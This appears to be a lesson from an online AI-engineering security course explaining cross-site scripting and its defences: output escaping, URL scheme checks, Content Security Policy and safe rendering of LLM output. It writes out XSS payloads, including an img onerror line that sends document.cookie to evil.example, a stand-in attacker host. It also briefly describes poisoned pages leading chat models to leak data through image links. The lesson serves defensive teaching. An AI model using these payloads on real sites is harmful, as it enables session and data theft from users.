# XSS

*AI Engineer › Security › Common Attacks* · Full Access

Source: https://algorithmxlr8.io/ai/engineering/home/security/xss

Command Injection in the previous lesson ran an attacker's commands on the server. This lesson covers XSS or Cross Site Scripting. Here the attacker's code runs in other users' browsers. It happens when a page shows user content or LLM output without escaping it so the browser reads it as HTML and JavaScript.

![Unsanitized user content displayed directly on a page other users visit XSS letting an attacker's script run inside every visitor's own browser other users' sessions data or actions compromised through the injected script](../images/xss/1785976348171-867482226.png)

*This is exactly what XSS does: letting an attacker's script run inside every visitor's own browser through unsanitized displayed content.*

---

## 1. Introduction

### 1.1 What is it?

XSS (Cross Site Scripting) is an attack where untrusted content is placed into a web page in a way that the browser runs as script. The script runs with the site's own origin. So it can read what the page shows and call the site's APIs as the logged in user and change the page.

### 1.2 Why does it exist?

It exists because HTML mixes structure and content in one text stream. If a comment contains <script> or an onerror attribute and the server pastes it into HTML as is then the browser cannot tell the developer's markup from the attacker's. Output escaping turns those characters into harmless text.

### 1.3 Why should you learn it?

One stored XSS bug can attack every user who opens a page. It is tracked as CWE-79 and grouped under Injection in the OWASP Top 10. AI chat apps add a new source of untrusted HTML. The model's answer can contain markup copied from a poisoned web page or document so LLM output must be escaped like user input.

---

## 2. Real-World Story & Problem It Solves

### 2.1 Real-life example

> 💡 **Real-life example**
> 
> A public bulletin board that lets anyone post a note without review could have a hidden harmful trick embedded in a note that affects everyone who reads it later. XSS embeds that same kind of hidden trick into displayed web content affecting every later visitor.

### 2.2 Business problem

> 💡 **Business problem**
> 
> A team's comment section showed comments without escaping. An attacker posted a comment with an image tag whose onerror handler sent each visitor's data to the attacker's server. Turning on template auto escaping and adding a Content Security Policy closed the hole.

### 2.3 Why this concept is needed

> 💡 **Why this concept is needed**
> 
> SQL and Command Injection attack the server. XSS attacks the users of your site through their own browsers. The fix is different too. You escape output for the place it is shown rather than only cleaning input when it arrives.

---

## 3. Core Concepts

### 3.1 Key terminology

| Term | Meaning |
|---|---|
| Output escaping | Turning characters like < > " and & into entities so the browser shows them as text |
| Stored XSS | The payload is saved in the database and runs for every later visitor |
| Reflected XSS | The payload comes from the current request such as a search query in the URL and is echoed back |
| DOM based XSS | Front end JavaScript writes untrusted data into the page with APIs like innerHTML |
| Content Security Policy | A response header that tells the browser which scripts may run on the page |

### 3.2 Fundamental principles

Command Injection runs malicious code on the server itself. XSS runs malicious code inside other users' browsers. The context decides the fix. HTML body text needs HTML escaping and attributes need quoted and escaped values and URLs need a scheme check.

![Command Injection covered in the previous lesson running malicious code on the server itself compared with XSS running malicious code inside other users' own browsers instead](../images/xss/1785976350131-467650087.png)

*This comparison shows exactly how XSS targets a different victim entirely the browser of every ordinary visitor.*

### 3.3 Important components

- Output escaping for the exact place the data is shown.
- The three types: stored and reflected and DOM based XSS.
- Safe front end APIs such as textContent instead of innerHTML.
- Defence in depth with Content Security Policy and HttpOnly cookies.

---

## 4. How It Works

### 4.1 Step-by-step workflow

> 💡 **Step-by-step workflow**
> 
> - An attacker submits content containing markup such as `<img src=x onerror=...>` or gets an LLM to output it.
> - The application inserts that content into a page.
> - If it was not escaped the browser parses the markup and runs the script in the site's origin.
> - If it was escaped the browser shows the characters as plain text and nothing runs.

### 4.2 Internal processing

The browser parses the whole response as HTML before any script runs. Escaped content becomes text nodes during parsing. Unescaped content becomes real elements and event handlers. That is why escaping must happen when the HTML is built and not later in the browser.

![An attacker submits content containing embedded malicious script code the application displaying that content directly to other users without escaping it checking if the application escapes or sanitizes the content before rendering it in the browser the script displaying as harmless plain text never executing if escaped the malicious script executing inside every visitor's browser automatically if unescaped](../images/xss/1785976351873-622871544.png)

*This flow is exactly the practical process behind how XSS succeeds or fails depending on output escaping.*

### 4.3 Data flow

Escaping is the main defence. A Content Security Policy is the safety net. It tells the browser to run only scripts from your own origin so an injected inline script is blocked even if one escape is missed. HttpOnly cookies cannot be read by JavaScript so XSS cannot simply steal the session cookie. The attacker can still act as the user inside the page though.

![Why preventing XSS matters for protecting every site visitor including a successful XSS attack stealing session cookies or performing actions as another user affecting every visitor who views the compromised page not just the attacker and applying Sanitization covered earlier in Module 2 specifically to browser-rendered content](../images/xss/1785976353590-842151433.png)

*Recognizing these benefits together is exactly why preventing XSS protects every ordinary user not just the account that submitted the malicious content.*

---

## 5. Architecture & System Design

### 5.1 Architecture diagram

User submitted content or LLM output enters the system and may contain markup. The template layer escapes it for the context where it is shown. The browser renders it as harmless text and a Content Security Policy blocks any inline script that slips through.

![User-submitted content entering the system potentially containing embedded script output escaping converting special characters into their safe literal representation the browser rendering the content as harmless text never as executable code every visitor seeing the content safely without any script ever running](../images/xss/1785976355212-425146358.png)

*This end-to-end view is exactly how output escaping structurally prevents XSS from ever executing in a visitor's browser.*

### 5.2 Component interaction

- The next lesson covers Prompt Injection where untrusted text changes an LLM's instructions. It completes the injection family in this module.
- It applies Sanitization from Module 2 to content shown in a browser.
- Session Security from Module 2 is often the target because XSS can act with the user's session.

### 5.3 Scalability considerations

Escaping is a fast string replacement and adds no noticeable cost even on large pages. A Content Security Policy is just a header.

### 5.4 Where it fits in production

XSS prevention applies wherever untrusted data reaches a page. That includes server templates and front end frameworks and admin dashboards and emails rendered as HTML and chat UIs that show LLM answers.

---

## 6. Examples

### 6.1 Beginner example

The same comment rendered without and with html.escape from Python's standard library.

```python
import html

comment = '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">'


def render_unsafe(text):
    return f"<div class='comment'>{text}</div>"


def render_safe(text):
    return f"<div class='comment'>{html.escape(text)}</div>"


print(render_unsafe(comment))
print(render_safe(comment))
```

```text
<div class='comment'><img src=x onerror="fetch('https://evil.example/?c='+document.cookie)"></div>
<div class='comment'>&lt;img src=x onerror=&quot;fetch(&#x27;https://evil.example/?c=&#x27;+document.cookie)&quot;&gt;</div>
```

In the first line the browser would create a real img element. The image fails to load so onerror runs and sends data to the attacker. In the second line every special character is an entity so the browser just shows the text.

### 6.2 Intermediate example

Templates with auto escaping do this for you. This example uses Jinja2 with autoescape=True and shows two cases escaping alone does not cover. A javascript: URL is not changed by HTML escaping so the code checks the scheme. Marking a value as Markup turns escaping off for it.

```python
from urllib.parse import urlparse

from jinja2 import Environment
from markupsafe import Markup

env = Environment(autoescape=True)
template = env.from_string('<p>{{ name }}</p>\n<a href="{{ website }}">site</a>\n<p title="{{ bio }}">bio</p>')


def safe_url(url):
    return url if urlparse(url).scheme in ("http", "https") else "#"


profile = {
    "name": "<script>alert(1)</script>",
    "website": "javascript:alert(document.cookie)",
    "bio": '" onmouseover="alert(1)',
}

print(template.render(**profile))
print("---")
print(template.render(name=profile["name"], website=safe_url(profile["website"]), bio=profile["bio"]))
print("---")
print(template.render(name=Markup(profile["name"]), website="#", bio="ok"))
```

```text
<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>
<a href="javascript:alert(document.cookie)">site</a>
<p title="&#34; onmouseover=&#34;alert(1)">bio</p>
---
<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>
<a href="#">site</a>
<p title="&#34; onmouseover=&#34;alert(1)">bio</p>
---
<p><script>alert(1)</script></p>
<a href="#">site</a>
<p title="ok">bio</p>
```

The script tag and the quote that tried to break out of the title attribute are escaped. The javascript: link survives escaping because it has no special HTML characters so safe_url allows only http and https. The last render shows how Markup or the |safe filter brings XSS back. Use them only on HTML you produced yourself.

### 6.3 Real-world production example

> 💡 **Real-world production example**
> 
> Chat apps that render LLM answers as Markdown or HTML face a newer version of this bug. A model can be tricked by a poisoned web page or file into writing an image tag or a link that carries the user's data to an attacker's server. Security researchers have shown such data leaks in several well known AI chat products. The fix is to escape the model output and allow only a small set of formatting and safe URLs.

---

## 7. Code Implementation

### 7.1 Complete implementation

This implementation renders LLM output safely in a FastAPI endpoint. It escapes everything first and then turns a small Markdown subset back into HTML. Links are allowed only for http and https and the response carries a strict Content Security Policy.

```python
import html
import re
from urllib.parse import urlparse

from fastapi import FastAPI
from fastapi.responses import HTMLResponse
from fastapi.testclient import TestClient

LINK = re.compile(r"\[([^\]]+)\]\(([^)\s]+)\)")
BOLD = re.compile(r"\*\*(.+?)\*\*")


def render_llm_markdown(text: str) -> str:
    escaped = html.escape(text)

    def link(match):
        label, url = match.group(1), html.unescape(match.group(2))
        if urlparse(url).scheme not in ("http", "https"):
            return label
        return f'<a href="{html.escape(url)}" rel="nofollow noopener" target="_blank">{label}</a>'

    escaped = LINK.sub(link, escaped)
    escaped = BOLD.sub(r"<strong>\1</strong>", escaped)
    return escaped.replace("\n", "<br>")


app = FastAPI()
CSP = "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'"


@app.get("/answer", response_class=HTMLResponse)
def answer():
    llm_output = (
        "**Refund policy**: see [our docs](https://example.in/refunds).\n"
        "<img src=x onerror=alert(document.cookie)>\n"
        "[free recharge](javascript:stealCookies)"
    )
    body = f"<div class='answer'>{render_llm_markdown(llm_output)}</div>"
    return HTMLResponse(body, headers={"Content-Security-Policy": CSP})


client = TestClient(app)
response = client.get("/answer")
print(response.text.replace("<br>", "<br>\n"))
print("CSP:", response.headers["content-security-policy"])
```

```text
<div class='answer'><strong>Refund policy</strong>: see <a href="https://example.in/refunds" rel="nofollow noopener" target="_blank">our docs</a>.<br>
&lt;img src=x onerror=alert(document.cookie)&gt;<br>
free recharge</div>
CSP: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

### 7.2 Code explanation

- render_llm_markdown escapes the whole text first so any HTML the model wrote becomes plain text.
- Only bold and links are turned back into HTML and links pass a scheme check. The javascript: link becomes plain text.
- Link URLs are escaped again when placed in the href attribute and get rel=nofollow noopener.
- The Content Security Policy allows scripts only from the site itself so an inline script would be blocked even if a bug let one through.
- TestClient runs the app in process so you can check the exact HTML and headers without a server.

### 7.3 Best coding practices

- Use a template engine or front end framework that escapes by default.
- Escape for the context. Check URL schemes and never place untrusted data inside script blocks or event handlers.
- Avoid innerHTML and dangerouslySetInnerHTML and Markup and |safe with untrusted data.
- When rich HTML is needed clean it with an allowlist sanitizer such as DOMPurify.
- Send a Content Security Policy and set session cookies HttpOnly.

---

## 8. Libraries & Ecosystem

### 8.1 Popular libraries

- html.escape and markupsafe.escape in Python escape text for HTML.
- Jinja2 escapes by default when autoescape is on. Django templates escape by default too.
- DOMPurify cleans HTML in the browser with an allowlist when you must allow rich content.

### 8.2 Frameworks

Front end frameworks such as React and Vue and Angular escape values placed in templates by default. The risky escape hatches are React's dangerouslySetInnerHTML and Vue's v-html and Angular's bypassSecurityTrust methods.

### 8.3 Tools

Browsers support Content Security Policy and Trusted Types. Trusted Types makes DOM sinks like innerHTML reject plain strings so DOM based XSS is caught early. Scanners such as OWASP ZAP and Burp Suite find reflected and stored XSS in running apps.

### 8.4 When to use each

Use auto escaping templates for all pages. Use a sanitizer only where rich HTML is truly needed. Add CSP and HttpOnly cookies everywhere as a second layer.

---

## 9. Advantages & Limitations

### 9.1 Benefits

- Auto escaping stops most XSS with no extra work per page.
- CSP blocks injected inline scripts even when an escape is missed.
- HttpOnly cookies stop session cookie theft through document.cookie.

### 9.2 Drawbacks

- Each context needs its own rule. HTML body and attributes and URLs and JavaScript all differ.
- Rich text features need a sanitizer and careful configuration.
- A strict CSP can break old inline scripts and needs some refactoring.

### 9.3 Trade-offs

Escaping and CSP take a little setup and some care with rich content. In return they remove one of the most common web vulnerabilities.

### 9.4 Common mistakes

- Escaping in one place but forgetting another context such as an href or a value placed inside a script block.
- Using |safe or Markup or dangerouslySetInnerHTML on user or LLM content.
- Trusting LLM output because it came from your own backend.
- Thinking CORS protects against XSS. CORS controls which other origins can read your API responses. It does nothing against script running inside your own page.

---

## 10. Best Practices

### 10.1 Industry standards

OWASP's Cross Site Scripting Prevention Cheat Sheet recommends frameworks that escape by default plus output encoding for each context and HTML sanitization for rich content. It lists CSP and HttpOnly cookies as defence in depth.

### 10.2 Optimization techniques

Start CSP in report only mode with Content-Security-Policy-Report-Only. Fix what it reports and then enforce it.

### 10.3 Performance recommendations

Escaping and CSP have no meaningful performance cost. Sanitizing large rich HTML on every view can be slow so sanitize once when saving and also escape on output.

---

## 11. Real Company Usage

### 11.1 Samy worm on MySpace

In 2005 the Samy worm used a stored XSS bug in MySpace profiles. Anyone who viewed an infected profile added the author as a friend and copied the worm to their own profile. Over a million profiles were affected within about a day.

### 11.2 TweetDeck

In 2014 a tweet containing a script spread through TweetDeck because the app rendered tweets without proper escaping. The tweet retweeted itself for everyone who saw it and Twitter briefly took TweetDeck offline to fix it.

### 11.3 GitHub Content Security Policy

GitHub has written publicly about its long work on a strict Content Security Policy. It treats CSP as a layer that limits the damage of any XSS bug that gets past escaping.

### 11.4 React and Django defaults

React escapes values in JSX and Django templates escape variables by default. Both name their escape hatches clearly (dangerouslySetInnerHTML and the safe filter) so reviewers can spot them.

### 11.5 Trusted Types

Google built Trusted Types to stop DOM based XSS. It is supported in Chromium based browsers and Google has written about using it across its own web apps.

### 11.6 LLM chat interfaces

Research on AI chat products has shown that rendering model output as Markdown images or HTML can leak conversation data to an attacker's server. Vendors responded by limiting which image URLs render and by escaping model output.

### 11.7 Production architecture

A typical production setup uses auto escaping templates or a framework that escapes by default. It sanitizes rich text with an allowlist and sends a strict CSP. Session cookies are HttpOnly and Secure and SameSite.

---

## 12. Hands-on Project

### 12.1 Build a real-world application

Build a comment page and an LLM answer page with FastAPI and Jinja2 and make both safe against XSS.

### 12.2 Step-by-step implementation

1. Write a vulnerable version that inserts comments with an f-string.
2. Break it with a script tag and an onerror payload and a javascript: link.
3. Switch to Jinja2 with autoescape and add a URL scheme check.
4. Render a sample LLM answer with the safe Markdown subset from section 7.
5. Add a CSP header and confirm the payloads now show as plain text.

### 12.3 Production-ready approach

A production ready approach escapes all output by default and treats both user content and LLM output as untrusted. It sanitizes rich HTML with an allowlist and enforces CSP with HttpOnly cookies.

---

## 13. Production Tips & Debugging

### 13.1 Common bugs

A common bug is one template or component that bypasses escaping with |safe or innerHTML. Another is building an href from user input without checking the scheme. A third is a front end that renders Markdown from an LLM with raw HTML enabled.

### 13.2 Debugging techniques

Search the code for |safe and Markup and innerHTML and dangerouslySetInnerHTML and v-html. Try payloads such as <img src=x onerror=alert(1)> in every input and watch the browser console for CSP violations.

### 13.3 Monitoring

Send CSP violation reports to an endpoint with the report-uri or report-to directive. A spike in reports often means someone is probing for XSS or a deploy broke a script.

### 13.4 Logging

Log CSP reports and blocked payloads with the page and user ID. Avoid logging full payloads into dashboards that render HTML or you create a new XSS in your own admin tools.

### 13.5 Security

XSS connects to Sanitization and Session Security from Module 2. It also leads into Prompt Injection next and Model Output Filtering in Module 6 which treat LLM output as untrusted.

### 13.6 Cost optimization

Auto escaping and CSP are cheap to add. A stored XSS bug can compromise many user accounts at once which costs far more to clean up.

---

## 14. Summary

### 14.1 Key takeaways

- XSS runs an attacker's script in other users' browsers through unescaped content.
- Escape output for its context and check URL schemes.
- CSP and HttpOnly cookies limit the damage of any missed escape.
- Treat LLM output as untrusted content before showing it in a page.

### 14.2 Important points to remember

- Use templates and frameworks that escape by default.
- Avoid |safe and innerHTML with untrusted content.
- The next lesson covers Prompt Injection where untrusted text hijacks an LLM's instructions.

### 14.3 Quick revision

XSS lets an attacker's script run in other users' browsers through unescaped content. Context aware escaping and CSP and HttpOnly cookies stop it. The next lesson covers Prompt Injection where untrusted text hijacks an LLM's instructions.

